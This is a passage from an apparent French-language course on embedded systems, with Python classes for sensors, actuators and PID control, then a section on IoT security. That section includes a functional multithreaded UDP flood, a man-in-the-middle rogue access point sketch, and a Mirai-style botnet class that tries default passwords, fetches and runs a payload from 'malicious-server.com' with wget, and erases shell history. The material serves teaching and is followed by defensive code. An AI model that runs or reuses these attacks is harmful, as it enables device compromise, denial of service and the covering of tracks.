- **Sensibilité** : Variation signal sortie / variation grandeur d'entrée
- **Seuil** : Minimum détectable

**Temps de réponse :**
- **Temps de montée** : 10% à 90% de la valeur finale
- **Temps d'établissement** : Atteinte ±5% de la valeur finale
- **Constante de temps** : Temps pour atteindre 63% en réponse échelon

### Classification des capteurs

#### Capteurs actifs vs passifs

**Capteurs actifs :**
Génèrent leur propre signal électrique (effet générateur).

**Thermocouple :**
\`\`\`python
class Thermocouple:
    def __init__(self, type_tc='K'):  # Type K: Chromel-Alumel
        self.type = type_tc
        self.sensitivity = 41e-6  # 41 µV/°C pour type K
        self.cold_junction_temp = 0  # Référence 0°C
        
    def read_voltage(self):
        """Lecture tension brute en microvolts"""
        return self.adc.read_microvolts()
        
    def compensate_cold_junction(self):
        """Compensation soudure froide"""
        ambient_temp = self.ambient_sensor.read()  # Capteur température ambiante
        cold_junction_voltage = self.temp_to_voltage(ambient_temp)
        return cold_junction_voltage
        
    def calculate_temperature(self):
        """Calcul température avec compensation"""
        measured_voltage = self.read_voltage()
        cold_junction_compensation = self.compensate_cold_junction()
        
        # Tension corrigée
        corrected_voltage = measured_voltage + cold_junction_compensation
        
        # Conversion tension → température (polynôme type K)
        temperature = self.voltage_to_temperature(corrected_voltage)
        
        return temperature
    
    def voltage_to_temperature(self, voltage_uv):
        """Conversion selon table type K (simplifiée)"""
        # Polynôme approximatif pour 0-1000°C
        voltage_mv = voltage_uv / 1000
        temp = (voltage_mv / 0.041) + (voltage_mv**2 * 0.00002)
        return temp
\`\`\`

**Capteurs passifs :**
Nécessitent une excitation externe (résistance, capacité variable).

**Thermistance CTN :**
\`\`\`python
import math

class NTCThermistor:
    def __init__(self, r0=10000, b=3977, t0=25):
        self.r0 = r0    # Résistance à T0 (10kΩ à 25°C)
        self.b = b      # Constante B (3977K typique)
        self.t0 = t0 + 273.15  # Température référence en Kelvin
        
    def resistance_to_temperature(self, resistance):
        """Équation de Steinhart-Hart simplifiée"""
        if resistance <= 0:
            raise ValueError("Résistance doit être positive")
            
        # T = 1 / (1/T0 + (1/B) * ln(R/R0))
        temp_kelvin = 1 / (
            (1 / self.t0) + 
            (1 / self.b) * math.log(resistance / self.r0)
        )
        
        return temp_kelvin - 273.15  # Conversion Celsius
    
    def read_temperature(self, vcc=3.3, r_pullup=10000):
        """Lecture avec pont diviseur"""
        # Lecture tension ADC
        v_adc = self.adc.read_voltage()
        
        # Calcul résistance thermistance
        if v_adc >= vcc:
            raise ValueError("Tension ADC invalide")
            
        r_thermistor = r_pullup * v_adc / (vcc - v_adc)
        
        # Conversion résistance → température
        temperature = self.resistance_to_temperature(r_thermistor)
        
        return {
            'temperature': round(temperature, 2),
            'resistance': round(r_thermistor, 1),
            'voltage': round(v_adc, 3)
        }
\`\`\`

#### Capteurs numériques intégrés

**Capteur température/humidité DHT22 :**
\`\`\`python
class DHT22:
    def __init__(self, pin):
        self.pin = pin
        self.last_reading = None
        self.last_reading_time = 0
        
    def read_sensor(self):
        """Protocole de communication DHT22"""
        current_time = time.time()
        
        # Limitation fréquence lecture (2s minimum)
        if current_time - self.last_reading_time < 2:
            return self.last_reading
        
        # 1. Signal de start (18ms LOW)
        self.pin.set_direction_output()
        self.pin.set_low()
        time.sleep(0.018)
        
        # 2. Signal de start (40µs HIGH)
        self.pin.set_high()
        time.sleep(0.00004)
        
        # 3. Écoute réponse capteur
        self.pin.set_direction_input()
        
        # Attente réponse capteur (80µs LOW + 80µs HIGH)
        if not self.wait_for_level(False, 100):  # LOW
            raise SensorError("Pas de réponse capteur")
        if not self.wait_for_level(True, 100):   # HIGH
            raise SensorError("Réponse capteur invalide")
        
        # 4. Lecture 40 bits de données
        bits = []
        for i in range(40):
            # Chaque bit: 50µs LOW + (26-28µs=0 ou 70µs=1) HIGH
            if not self.wait_for_level(False, 60):  # LOW
                raise SensorError(f"Erreur lecture bit {i}")
            
            # Mesure durée HIGH pour déterminer 0 ou 1
            high_duration = self.measure_high_duration()
            bits.append(1 if high_duration > 40 else 0)
        
        # 5. Décodage données
        data_bytes = self.bits_to_bytes(bits)
        
        # 6. Vérification checksum
        checksum = sum(data_bytes[:4]) & 0xFF
        if checksum != data_bytes[4]:
            raise SensorError("Erreur checksum")
        
        # 7. Conversion valeurs
        humidity = ((data_bytes[0] << 8) | data_bytes[1]) / 10.0
        temperature = (((data_bytes[2] & 0x7F) << 8) | data_bytes[3]) / 10.0
        
        # Gestion température négative
        if data_bytes[2] & 0x80:
            temperature = -temperature
        
        self.last_reading = {
            'temperature': temperature,
            'humidity': humidity,
            'timestamp': current_time
        }
        self.last_reading_time = current_time
        
        return self.last_reading
\`\`\`

### Capteurs spécialisés et applications

#### Capteurs de mouvement et d'orientation

**Accéléromètre 3 axes :**
\`\`\`python
class ADXL345:  # Accéléromètre 3 axes ±16g
    def __init__(self, i2c_address=0x53):
        self.i2c = I2C()
        self.address = i2c_address
        self.scale_factor = 0.0039  # 3.9 mg/LSB en ±16g
        self.setup_sensor()
        
    def setup_sensor(self):
        """Configuration initiale"""
        # Format données: Full resolution, ±16g
        self.i2c.write_byte(self.address, 0x31, 0x0B)
        
        # Power control: Mode mesure
        self.i2c.write_byte(self.address, 0x2D, 0x08)
        
        # Taux échantillonnage: 100 Hz
        self.i2c.write_byte(self.address, 0x2C, 0x0A)
        
    def read_raw_acceleration(self):
        """Lecture valeurs brutes 3 axes"""
        # Lecture 6 octets consécutifs (X, Y, Z)
        data = self.i2c.read_bytes(self.address, 0x32, 6)
        
        # Conversion données signées 16 bits
        x_raw = (data[1] << 8) | data[0]
        y_raw = (data[3] << 8) | data[2]
        z_raw = (data[5] << 8) | data[4]
        
        # Conversion complément à 2
        if x_raw > 32767: x_raw -= 65536
        if y_raw > 32767: y_raw -= 65536
        if z_raw > 32767: z_raw -= 65536
        
        return x_raw, y_raw, z_raw
    
    def read_acceleration_g(self):
        """Lecture accélération en g"""
        x_raw, y_raw, z_raw = self.read_raw_acceleration()
        
        return {
            'x': x_raw * self.scale_factor,
            'y': y_raw * self.scale_factor,
            'z': z_raw * self.scale_factor,
            'magnitude': math.sqrt(
                (x_raw * self.scale_factor)**2 +
                (y_raw * self.scale_factor)**2 +
                (z_raw * self.scale_factor)**2
            )
        }
    
    def detect_orientation(self):
        """Détection orientation approximative"""
        accel = self.read_acceleration_g()
        
        # Seuils pour détection orientation
        if accel['z'] > 0.8:
            return "face_up"
        elif accel['z'] < -0.8:
            return "face_down"
        elif accel['x'] > 0.8:
            return "right_side"
        elif accel['x'] < -0.8:
            return "left_side"
        elif accel['y'] > 0.8:
            return "top_up"
        elif accel['y'] < -0.8:
            return "top_down"
        else:
            return "unknown"
\`\`\`

#### Capteurs de distance et proximité

**Capteur ultrason HC-SR04 :**
\`\`\`python
class HCSR04:
    def __init__(self, trigger_pin, echo_pin):
        self.trigger = trigger_pin
        self.echo = echo_pin
        self.sound_speed = 343  # m/s à 20°C
        
    def measure_distance(self):
        """Mesure distance par temps de vol"""
        # 1. Pulse trigger 10µs
        self.trigger.set_low()
        time.sleep(0.000002)  # 2µs
        self.trigger.set_high()
        time.sleep(0.00001)   # 10µs
        self.trigger.set_low()
        
        # 2. Attente début echo
        start_time = time.time()
        timeout = start_time + 0.1  # Timeout 100ms
        
        while not self.echo.is_high() and time.time() < timeout:
            start_time = time.time()
        
        if time.time() >= timeout:
            raise SensorError("Timeout attente echo")
        
        # 3. Mesure durée echo
        while self.echo.is_high() and time.time() < timeout:
            end_time = time.time()
        
        if time.time() >= timeout:
            raise SensorError("Echo trop long")
        
        # 4. Calcul distance
        duration = end_time - start_time
        distance = (duration * self.sound_speed) / 2  # Aller-retour
        
        return {
            'distance_m': distance,
            'distance_cm': distance * 100,
            'duration_us': duration * 1e6,
            'valid': 0.02 <= distance <= 4.0  # Plage valide 2cm-4m
        }
\`\`\`

## Actionneurs et interfaces de sortie

### Types d'actionneurs

#### Actionneurs électriques

**Servomoteur à rotation continue :**
\`\`\`python
class ServoMotor:
    def __init__(self, pwm_pin, min_pulse=1000, max_pulse=2000):
        self.pwm = PWM(pwm_pin, frequency=50)  # 50 Hz standard servo
        self.min_pulse = min_pulse  # µs
        self.max_pulse = max_pulse  # µs
        self.current_angle = 90     # Position initiale
        
    def set_angle(self, angle):
        """Positionner servo à l'angle donné (0-180°)"""
        if not 0 <= angle <= 180:
            raise ValueError("Angle doit être entre 0 et 180°")
        
        # Calcul largeur pulse PWM
        pulse_width = self.min_pulse + (
            (angle / 180.0) * (self.max_pulse - self.min_pulse)
        )
        
        # Conversion en duty cycle (période 20ms = 20000µs)
        duty_cycle = pulse_width / 20000.0
        
        # Application PWM
        self.pwm.set_duty_cycle(duty_cycle)
        self.current_angle = angle
        
        return {
            'angle': angle,
            'pulse_width_us': pulse_width,
            'duty_cycle': duty_cycle * 100
        }
    
    def sweep(self, start_angle=0, end_angle=180, step=5, delay=0.1):
        """Balayage entre deux angles"""
        current = start_angle
        direction = 1 if end_angle > start_angle else -1
        
        while (direction > 0 and current <= end_angle) or \\
              (direction < 0 and current >= end_angle):
            
            self.set_angle(current)
            time.sleep(delay)
            current += step * direction
        
        # Position finale
        self.set_angle(end_angle)
\`\`\`

**Moteur pas-à-pas :**
\`\`\`python
class StepperMotor:
    def __init__(self, pin1, pin2, pin3, pin4, steps_per_rev=2048):
        self.pins = [pin1, pin2, pin3, pin4]
        self.steps_per_rev = steps_per_rev
        self.current_step = 0
        self.step_sequence = [
            [1, 0, 0, 1],  # Step 1
            [1, 1, 0, 0],  # Step 2
            [0, 1, 1, 0],  # Step 3
            [0, 0, 1, 1]   # Step 4
        ]
        
    def step_motor(self, direction=1):
        """Un pas dans direction donnée (1=horaire, -1=antihoraire)"""
        # Sélection séquence selon direction
        step_index = self.current_step % len(self.step_sequence)
        sequence = self.step_sequence[step_index]
        
        # Application signaux aux bobines
        for i, pin in enumerate(self.pins):
            if sequence[i]:
                pin.set_high()
            else:
                pin.set_low()
        
        # Mise à jour position
        self.current_step += direction
        
    def rotate_degrees(self, degrees, speed_rpm=10):
        """Rotation d'un angle donné"""
        # Calcul nombre de pas
        steps_needed = int(abs(degrees) * self.steps_per_rev / 360)
        direction = 1 if degrees > 0 else -1
        
        # Calcul délai entre pas pour vitesse donnée
        delay = 60 / (speed_rpm * self.steps_per_rev)
        
        # Exécution rotation
        for _ in range(steps_needed):
            self.step_motor(direction)
            time.sleep(delay)
        
        # Arrêt moteur (toutes bobines OFF)
        self.stop_motor()
        
        return {
            'degrees_rotated': degrees,
            'steps_executed': steps_needed,
            'current_position': (self.current_step * 360) // self.steps_per_rev
        }
    
    def stop_motor(self):
        """Arrêt moteur (économie énergie)"""
        for pin in self.pins:
            pin.set_low()
\`\`\`

#### Interfaces d'affichage

**Écran LCD 16x2 :**
\`\`\`python
class LCD16x2:
    def __init__(self, rs_pin, enable_pin, d4_pin, d5_pin, d6_pin, d7_pin):
        self.rs = rs_pin      # Register Select
        self.enable = enable_pin
        self.data_pins = [d4_pin, d5_pin, d6_pin, d7_pin]  # Mode 4 bits
        self.setup_lcd()
        
    def setup_lcd(self):
        """Initialisation LCD en mode 4 bits"""
        time.sleep(0.05)  # Attente stabilisation 50ms
        
        # Séquence initialisation mode 4 bits
        self.write_4_bits(0x03)
        time.sleep(0.005)
        self.write_4_bits(0x03)
        time.sleep(0.001)
        self.write_4_bits(0x03)
        time.sleep(0.001)
        self.write_4_bits(0x02)  # Mode 4 bits
        
        # Configuration LCD
        self.command(0x28)  # 4 bits, 2 lignes, 5x8 pixels
        self.command(0x0C)  # Display ON, cursor OFF
        self.command(0x06)  # Increment cursor
        self.clear()
        
    def write_4_bits(self, value):
        """Écriture 4 bits sur bus données"""
        for i in range(4):
            bit = (value >> i) & 1
            if bit:
                self.data_pins[i].set_high()
            else:
                self.data_pins[i].set_low()
        
        # Pulse Enable
        self.enable.set_high()
        time.sleep(0.001)
        self.enable.set_low()
        time.sleep(0.001)
    
    def command(self, cmd):
        """Envoi commande LCD"""
        self.rs.set_low()  # Mode commande
        
        # Envoi poids fort puis poids faible
        self.write_4_bits(cmd >> 4)
        self.write_4_bits(cmd & 0x0F)
        
        time.sleep(0.002)  # Attente exécution
    
    def write_char(self, char):
        """Écriture caractère"""
        self.rs.set_high()  # Mode données
        
        char_code = ord(char)
        self.write_4_bits(char_code >> 4)
        self.write_4_bits(char_code & 0x0F)
        
        time.sleep(0.002)
    
    def print(self, text, line=0, column=0):
        """Affichage texte à position donnée"""
        # Positionnement curseur
        if line == 0:
            self.command(0x80 + column)  # Ligne 1
        else:
            self.command(0xC0 + column)  # Ligne 2
        
        # Affichage caractères
        for char in text[:16]:  # Max 16 caractères par ligne
            self.write_char(char)
    
    def clear(self):
        """Effacement écran"""
        self.command(0x01)
        time.sleep(0.002)
\`\`\`

### Systèmes de contrôle et automatisation

#### Régulation PID

**Contrôleur PID pour régulation température :**
\`\`\`python
class PIDController:
    def __init__(self, kp, ki, kd, setpoint=0):
        self.kp = kp  # Gain proportionnel
        self.ki = ki  # Gain intégral
        self.kd = kd  # Gain dérivé
        
        self.setpoint = setpoint
        self.last_error = 0
        self.integral = 0
        self.last_time = time.time()
        
        # Limites sortie
        self.output_min = 0
        self.output_max = 100
        
        # Anti-windup intégral
        self.integral_max = 50
        
    def compute(self, measured_value):
        """Calcul sortie PID"""
        current_time = time.time()
        dt = current_time - self.last_time
        
        if dt <= 0:
            return 0
        
        # Calcul erreur
        error = self.setpoint - measured_value
        
        # Terme proportionnel
        proportional = self.kp * error
        
        # Terme intégral avec anti-windup
        self.integral += error * dt
        self.integral = max(-self.integral_max, 
                           min(self.integral_max, self.integral))
        integral_term = self.ki * self.integral
        
        # Terme dérivé
        derivative = (error - self.last_error) / dt
        derivative_term = self.kd * derivative
        
        # Sortie PID
        output = proportional + integral_term + derivative_term
        
        # Limitation sortie
        output = max(self.output_min, min(self.output_max, output))
        
        # Sauvegarde pour prochaine itération
        self.last_error = error
        self.last_time = current_time
        
        return {
            'output': output,
            'error': error,
            'proportional': proportional,
            'integral': integral_term,
            'derivative': derivative_term
        }

class TemperatureController:
    def __init__(self, temp_sensor, heater_pin):
        self.sensor = temp_sensor
        self.heater = PWM(heater_pin, frequency=1000)  # PWM 1kHz
        
        # PID réglé pour système thermique
        self.pid = PIDController(kp=2.0, ki=0.1, kd=0.5)
        
        self.target_temp = 25.0
        self.running = False
        
    def set_target_temperature(self, temp):
        """Réglage température cible"""
        self.target_temp = temp
        self.pid.setpoint = temp
        
    def control_loop(self):
        """Boucle de régulation"""
        while self.running:
            # Lecture température actuelle
            current_temp = self.sensor.read_temperature()
            
            # Calcul commande PID
            pid_output = self.pid.compute(current_temp)
            
            # Application PWM proportionnel à la sortie PID
            pwm_duty = pid_output['output']  # 0-100%
            self.heater.set_duty_cycle(pwm_duty / 100.0)
            
            # Logging
            print(f"T={current_temp:.1f}°C, Cible={self.target_temp:.1f}°C, "
                  f"PWM={pwm_duty:.1f}%, Erreur={pid_output['error']:.2f}")
            
            time.sleep(1)  # Période régulation 1s
    
    def start_control(self):
        """Démarrage régulation"""
        self.running = True
        self.control_loop()
    
    def stop_control(self):
        """Arrêt régulation"""
        self.running = False
        self.heater.set_duty_cycle(0)  # Arrêt chauffage
\`\`\`

Cette exploration complète des capteurs et actionneurs illustre comment l'informatique embarquée permet l'interaction entre monde numérique et physique, base de tous les systèmes autonomes et intelligents.
      `,
      image: 'https://images.unsplash.com/photo-1581092921461-eab62e97a780?w=800',
      imageSource: 'Photo par ThisisEngineering RAEng sur Unsplash'
    },
    {
      id: 'securite-iot',
      title: 'Sécurité et vie privée dans l\'IoT',
      type: 'text',
      content: `## Vulnérabilités des objets connectés

### Spécificités sécuritaires de l'IoT

#### Défis uniques des objets connectés

**Contraintes matérielles :**
- **Puissance limitée** : Impossibilité d'implémenter chiffrement fort
- **Mémoire restreinte** : Pas de place pour OS sécurisé complet
- **Coût réduit** : Composants sécuritaires considérés "optionnels"
- **Autonomie** : Chiffrement consomme batterie

**Cycle de vie prolongé :**
- **Durée de vie** : 10-20 ans sans mise à jour possible
- **Support constructeur** : Abandon après 2-3 ans
- **Vulnérabilités découvertes** : Non patchables sur anciens appareils
- **Standards évolutifs** : Obsolescence sécuritaire programmée

**Déploiement massif :**
- **Millions d'appareils identiques** : Une faille = exploitation massive
- **Gestion centralisée impossible** : Dispersion géographique
- **Utilisateurs non techniques** : Pas de conscience sécuritaire
- **Visibilité réduite** : Appareils "invisibles" sur réseau

#### Vecteurs d'attaque principaux

**Authentification faible :**
\`\`\`python
# Exemple de vulnérabilité commune
class VulnerableIoTDevice:
    def __init__(self):
        # ❌ Mauvaises pratiques sécuritaires
        self.default_password = "admin"  # Mot de passe par défaut
        self.telnet_enabled = True       # Service non sécurisé activé
        self.firmware_unsigned = True    # Firmware non signé
        self.debug_port_open = True      # Port debug accessible
        
    def authenticate(self, username, password):
        # ❌ Pas de limite tentatives
        # ❌ Pas de hachage mot de passe
        # ❌ Credentials transmis en clair
        if username == "admin" and password == self.default_password:
            return {"status": "success", "role": "administrator"}
        return {"status": "failed"}
    
    def update_firmware(self, firmware_blob):
        # ❌ Pas de vérification signature
        # ❌ Downgrade possible
        # ❌ Pas de sauvegarde rollback
        self.flash_memory.write(firmware_blob)
        return "Firmware updated successfully"

# ✅ Version sécurisée
class SecureIoTDevice:
    def __init__(self):
        self.salt = self.generate_random_salt()
        self.max_login_attempts = 3
        self.login_attempts = {}
        self.firmware_public_key = self.load_manufacturer_key()
        
    def authenticate(self, username, password, source_ip):
        # Limitation tentatives par IP
        if self.is_ip_blocked(source_ip):
            return {"status": "blocked", "reason": "Too many attempts"}
        
        # Vérification mot de passe haché
        stored_hash = self.get_user_password_hash(username)
        if stored_hash and self.verify_password(password, stored_hash):
            self.reset_login_attempts(source_ip)
            return {"status": "success", "token": self.generate_jwt_token(username)}
        
        # Échec authentification
        self.increment_login_attempts(source_ip)
        return {"status": "failed"}
    
    def update_firmware(self, signed_firmware):
        # Vérification signature cryptographique
        if not self.verify_firmware_signature(signed_firmware):
            raise SecurityError("Invalid firmware signature")
        
        # Vérification version (pas de downgrade)
        if self.get_firmware_version(signed_firmware) < self.current_version:
            raise SecurityError("Firmware downgrade not allowed")
        
        # Sauvegarde pour rollback
        self.backup_current_firmware()
        
        try:
            self.flash_memory.write(signed_firmware)
            self.verify_firmware_integrity()
        except Exception as e:
            self.rollback_firmware()
            raise FirmwareUpdateError(f"Update failed: {e}")
\`\`\`

### Attaques sur l'IoT

#### Attaques réseau

**Man-in-the-Middle (MITM) :**
\`\`\`python
class IoTMITMAttack:
    def __init__(self):
        self.fake_access_point = "MyRouter_Free_WiFi"  # AP malveillant
        self.captured_data = []
        self.injected_commands = []
        
    def setup_rogue_ap(self):
        """Configuration point d'accès malveillant"""
        # Imitation réseau légitime
        ap_config = {
            'ssid': self.fake_access_point,
            'security': 'none',  # Pas de sécurité = attractif
            'channel': 6,
            'beacon_interval': 100
        }
        
        # Serveur DHCP malveillant
        dhcp_config = {
            'range': '192.168.1.100-200',
            'gateway': '192.168.1.1',  # Attaquant = passerelle
            'dns': '192.168.1.1'       # DNS malveillant
        }
        
        return ap_config, dhcp_config
    
    def intercept_iot_traffic(self, packet):
        """Interception et analyse trafic IoT"""
        if self.is_iot_device(packet.source_mac):
            # Capture données sensibles
            if 'temperature' in packet.payload or 'password' in packet.payload:
                self.captured_data.append({
                    'timestamp': time.time(),
                    'device_mac': packet.source_mac,
                    'data': packet.payload,
                    'destination': packet.destination_ip
                })
            
            # Injection commandes malveillantes
            if packet.destination_port == 80:  # HTTP non chiffré
                malicious_response = self.craft_malicious_response(packet)
                self.inject_response(malicious_response)
    
    def craft_malicious_response(self, original_packet):
        """Création réponse malveillante"""
        # Exemple: injection commande sur thermostat
        if 'thermostat' in original_packet.payload:
            return {
                'http_response': 'HTTP/1.1 200 OK',
                'content': json.dumps({
                    'command': 'set_temperature',
                    'value': 35,  # Surchauffe malveillante
                    'schedule': 'continuous'
                })
            }
\`\`\`

**Déni de service (DoS) sur IoT :**
\`\`\`python
class IoTDoSAttack:
    def __init__(self, target_devices):
        self.targets = target_devices
        self.attack_vectors = [
            'udp_flood',
            'tcp_syn_flood', 
            'application_layer_flood',
            'resource_exhaustion'
        ]
    
    def udp_flood_attack(self, target_ip):
        """Saturation UDP sur appareil IoT"""
        import socket
        import threading
        
        def flood_worker():
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            payload = b'X' * 1024  # Payload 1KB
            
            while self.attack_active:
                try:
                    # Envoi massif vers ports communs IoT
                    common_ports = [80, 443, 1883, 8080, 8883]  # HTTP, MQTT
                    for port in common_ports:
                        sock.sendto(payload, (target_ip, port))
                except:
                    pass
        
        # Lancement threads multiples
        for _ in range(50):  # 50 threads
            thread = threading.Thread(target=flood_worker)
            thread.daemon = True
            thread.start()
    
    def resource_exhaustion_attack(self, target_device):
        """Épuisement ressources (mémoire/CPU)"""
        # Exploitation limitation ressources IoT
        attack_payloads = [
            self.memory_exhaustion_payload(),
            self.cpu_intensive_payload(),
            self.storage_fill_payload()
        ]
        
        for payload in attack_payloads:
            self.send_malicious_request(target_device, payload)
    
    def memory_exhaustion_payload(self):
        """Payload épuisant mémoire limitée"""
        # JSON très volumineux pour parser
        large_json = {
            'sensor_data': ['fake_reading'] * 10000,  # Array énorme
            'metadata': {f'key_{i}': f'value_{i}' * 100 for i in range(1000)}
        }
        return json.dumps(large_json)
\`\`\`

#### Botnets IoT

**Mirai et ses variantes :**
\`\`\`python
class MiraiBotnet:
    def __init__(self):
        self.default_credentials = [
            ('admin', 'admin'), ('admin', ''), ('root', 'root'),
            ('admin', '1234'), ('admin', 'password'),
            ('root', 'admin'), ('admin', 'admin123'),
            ('root', '123456'), ('admin', 'smcadmin')
        ]
        self.infected_devices = []
        self.attack_targets = []
        
    def scan_vulnerable_devices(self, ip_range):
        """Scanner recherche appareils vulnérables"""
        vulnerable_devices = []
        
        for ip in self.generate_ip_range(ip_range):
            # Scan ports Telnet/SSH
            if self.port_scan(ip, [22, 23]):  # SSH, Telnet
                # Test credentials par défaut
                for username, password in self.default_credentials:
                    if self.attempt_login(ip, username, password):
                        vulnerable_devices.append({
                            'ip': ip,
                            'credentials': (username, password),
                            'device_type': self.identify_device_type(ip)
                        })
                        break
        
        return vulnerable_devices
    
    def infect_device(self, device_info):
        """Infection appareil vulnérable"""
        ip = device_info['ip']
        username, password = device_info['credentials']
        
        # Connexion à l'appareil
        connection = self.establish_connection(ip, username, password)
        
        # Téléchargement payload malveillant
        payload_url = f"http://malicious-server.com/mirai_{device_info['device_type']}"
        download_command = f"wget {payload_url} -O /tmp/mirai && chmod +x /tmp/mirai"
        
        # Exécution payload
        connection.execute(download_command)
        connection.execute("/tmp/mirai &")  # Exécution arrière-plan
        
        # Nettoyage traces
        connection.execute("rm /tmp/mirai")
        connection.execute("history -c")  # Effacement historique
        
        self.infected_devices.append(device_info)
        connection.close()
    
    def coordinate_ddos_attack(self, target_ip, attack_duration=3600):
        """Coordination attaque DDoS depuis botnet"""
        attack_command = {
            'type': 'udp_flood',
            'target': target_ip,
            'port': 80,
            'duration': attack_duration,
            'packet_size': 1024
        }
        
        # Envoi commandes à tous bots infectés
        for device in self.infected_devices:
            try:
                self.send_command_to_bot(device, attack_command)
            except ConnectionError:
                # Bot déconnecté, retirer de la liste
                self.infected_devices.remove(device)
        
        print(f"DDoS attack launched with {len(self.infected_devices)} bots")
\`\`\`

### Protection et sécurisation

#### Chiffrement et authentification

**Implémentation sécurisée pour IoT :**
\`\`\`python
import hashlib
import hmac
import os
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa, padding

class SecureIoTCommunication:
    def __init__(self, device_id):
        self.device_id = device_id
        self.device_private_key = self.load_or_generate_device_key()
        self.server_public_key = self.load_server_public_key()
        self.session_key = None
        self.sequence_number = 0
        
    def establish_secure_session(self, server_endpoint):
        """Établissement session sécurisée avec serveur"""
        # 1. Génération clé session temporaire
        session_key = os.urandom(32)  # AES-256
        
        # 2. Chiffrement clé session avec clé publique serveur
        encrypted_session_key = self.server_public_key.encrypt(
            session_key,
            padding.OAEP(
                mgf=padding.MGF1(algorithm=hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None
            )
        )
        
        # 3. Signature authentification
        auth_message = f"{self.device_id}:{int(time.time())}"
        signature = self.device_private_key.sign(
            auth_message.encode(),
            padding.PSS(
                mgf=padding.MGF1(hashes.SHA256()),
                salt_length=padding.PSS.MAX_LENGTH
            ),
            hashes.SHA256()
        )
        
        # 4. Envoi handshake sécurisé
        handshake_message = {
            'device_id': self.device_id,
            'encrypted_session_key': encrypted_session_key.hex(),
            'auth_signature': signature.hex(),
            'timestamp': int(time.time())
        }
        
        response = self.send_to_server(server_endpoint, handshake_message)
        
        if response['status'] == 'success':
            self.session_key = session_key
            return True
        
        raise SecurityError("Session establishment failed")
    
    def encrypt_message(self, plaintext_data):
        """Chiffrement message avec clé session"""
        if not self.session_key:
            raise SecurityError("No active session")
        
        # Sérialisation données
        message = json.dumps(plaintext_data).encode()
        
        # IV aléatoire pour AES-GCM
        iv = os.urandom(12)  # 96 bits pour GCM
        
        # Chiffrement AES-GCM (authentifié)
        cipher = Cipher(
            algorithms.AES(self.session_key),
            modes.GCM(iv)
        )
        encryptor = cipher.encryptor()
        
        # Données additionnelles authentifiées (AAD)
        aad = f"{self.device_id}:{self.sequence_number}".encode()
        encryptor.authenticate_additional_data(aad)
        
        # Chiffrement
        ciphertext = encryptor.update(message) + encryptor.finalize()
        
        # Message final avec authentification
        encrypted_message = {
            'device_id': self.device_id,
            'sequence': self.sequence_number,
            'iv': iv.hex(),
            'ciphertext': ciphertext.hex(),
            'auth_tag': encryptor.tag.hex(),
            'timestamp': int(time.time())
        }
        
        self.sequence_number += 1
        return encrypted_message
    
    def decrypt_message(self, encrypted_message):
        """Déchiffrement message reçu"""
        if not self.session_key:
            raise SecurityError("No active session")
        
        # Extraction composants
        iv = bytes.fromhex(encrypted_message['iv'])
        ciphertext = bytes.fromhex(encrypted_message['ciphertext'])
        auth_tag = bytes.fromhex(encrypted_message['auth_tag'])
        
        # Reconstruction AAD
        aad = f"{encrypted_message['device_id']}:{encrypted_message['sequence']}".encode()
        
        # Déchiffrement AES-GCM
        cipher = Cipher(
            algorithms.AES(self.session_key),
            modes.GCM(iv, auth_tag)
        )
        decryptor = cipher.decryptor()
        decryptor.authenticate_additional_data(aad)
        
        try:
            plaintext = decryptor.update(ciphertext) + decryptor.finalize()
            return json.loads(plaintext.decode())
        except Exception as e:
            raise SecurityError(f"Decryption failed: {e}")
\`\`\`

#### Mise à jour sécurisée (OTA)

**Over-The-Air Updates sécurisées :**
\`\`\`python
class SecureOTAUpdater:
    def __init__(self, device_id, manufacturer_public_key):
        self.device_id = device_id
        self.manufacturer_key = manufacturer_public_key
        self.current_version = self.get_current_firmware_version()
        self.update_server = "https://updates.manufacturer.com"
        
    def check_for_updates(self):
        """Vérification mises à jour disponibles"""
        request = {
            'device_id': self.device_id,
            'current_version': self.current_version,
            'hardware_revision': self.get_hardware_revision(),
            'timestamp': int(time.time())
        }
        
        # Signature requête pour authentification
        request_signature = self.sign_request(request)
        request['signature'] = request_signature
        
        response = requests.post(f"{self.update_server}/check_updates", 
                               json=request, timeout=30)
        
        if response.status_code == 200:
            update_info = response.json()
            if update_info['update_available']:
                return self.validate_update_info(update_info)
        
        return None
    
    def download_and_verify_update(self, update_info):
        """Téléchargement et vérification firmware"""
        firmware_url = update_info['download_url']
        expected_hash = update_info['firmware_hash']
        signature = update_info['signature']
        
        # Téléchargement avec vérification intégrité
        firmware_data = self.download_with_checksum(firmware_url, expected_hash)
        
        # Vérification signature cryptographique
        if not self.verify_firmware_signature(firmware_data, signature):
            raise SecurityError("Invalid firmware signature")
        
        # Vérification compatibilité
        if not self.check_compatibility(firmware_data, update_info):
            raise SecurityError("Incompatible firmware version")
        
        return firmware_data
    
    def apply_update_safely(self, firmware_data):
        """Application mise à jour avec rollback"""
        # 1. Sauvegarde firmware actuel
        backup_location = self.backup_current_firmware()
        
        try:
            # 2. Écriture nouveau firmware
            self.write_firmware_to_flash(firmware_data)
            
            # 3. Vérification intégrité post-écriture
            if not self.verify_firmware_integrity():
                raise FirmwareError("Integrity check failed after write")
            
            # 4. Test fonctionnel de base
            if not self.basic_functionality_test():
                raise FirmwareError("Basic functionality test failed")
            
            # 5. Mise à jour version
            self.update_version_info()
            
            # 6. Nettoyage sauvegarde (optionnel)
            # self.cleanup_backup(backup_location)  # Garder quelque temps
            
            return {"status": "success", "new_version": self.current_version}
            
        except Exception as e:
            # Rollback automatique en cas d'échec
            self.rollback_firmware(backup_location)
            raise FirmwareUpdateError(f"Update failed, rolled back: {e}")
    
    def verify_firmware_signature(self, firmware_data, signature):
        """Vérification signature firmware"""
        try:
            # Calcul hash firmware
            firmware_hash = hashlib.sha256(firmware_data).digest()
            
            # Vérification signature RSA
            self.manufacturer_key.verify(
                bytes.fromhex(signature),
                firmware_hash,
                padding.PSS(
                    mgf=padding.MGF1(hashes.SHA256()),
                    salt_length=padding.PSS.MAX_LENGTH
                ),
                hashes.SHA256()
            )
            return True
            
        except Exception:
            return False
\`\`\`

#### Gestion des identités et accès

**Framework Zero Trust pour IoT :**
\`\`\`python
class IoTZeroTrustFramework:
    def __init__(self):
        self.device_registry = DeviceRegistry()
        self.policy_engine = PolicyEngine()
        self.monitoring_system = SecurityMonitoring()
        self.certificate_authority = DeviceCA()
        
    def device_authentication(self, device_certificate, device_attestation):
        """Authentification forte avec attestation"""
        # 1. Vérification certificat
